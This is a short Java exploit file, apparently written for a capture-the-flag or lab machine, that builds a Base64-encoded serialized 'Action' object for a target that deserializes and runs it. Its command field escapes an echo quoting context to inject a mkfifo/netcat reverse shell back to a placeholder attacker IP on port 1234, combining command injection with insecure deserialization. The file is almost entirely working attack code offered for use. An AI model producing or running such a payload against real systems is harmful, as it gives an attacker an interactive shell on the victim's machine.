import java.util.*;
import java.io.*;

public class RPG {
    public static void main(String[] args) {
        String ip = "YOUR_IP";   // SEU_IP: ip da VPN / your VPN IP (ip a show tun0)
        String cmd = "trying\";rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc "
                + ip + " 1234 >/tmp/f;echo \"";

        try {
            String str = Serialize.toString(new Action("abc", cmd));
            System.out.println(str);
        } catch (Exception e) {
            System.out.println("aa");
        }
    }
}

class Action implements Serializable {
    public final String name;
    public final String command;
    public String output = "";

    public Action(String name, String command) {
        this.name = name;
        this.command = command;
    }

    public void action() throws IOException, ClassNotFoundException {
        String s = null;
        String[] cmd = {"/bin/sh", "-c", "echo \"" + this.command + "\""};
        Process p = Runtime.getRuntime().exec(cmd);
        BufferedReader stdInput = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String result = "";
        while ((s = stdInput.readLine()) != null) result += s + "\n";
        this.output = result;
    }
}

class Serialize {
    public static Object fromString(String s) throws IOException, ClassNotFoundException {
        byte[] data = Base64.getDecoder().decode(s);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data));
        Object o = ois.readObject();
        ois.close();
        return o;
    }

    public static String toString(Serializable o) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(o);
        oos.close();
        return Base64.getEncoder().encodeToString(baos.toByteArray());
    }
}
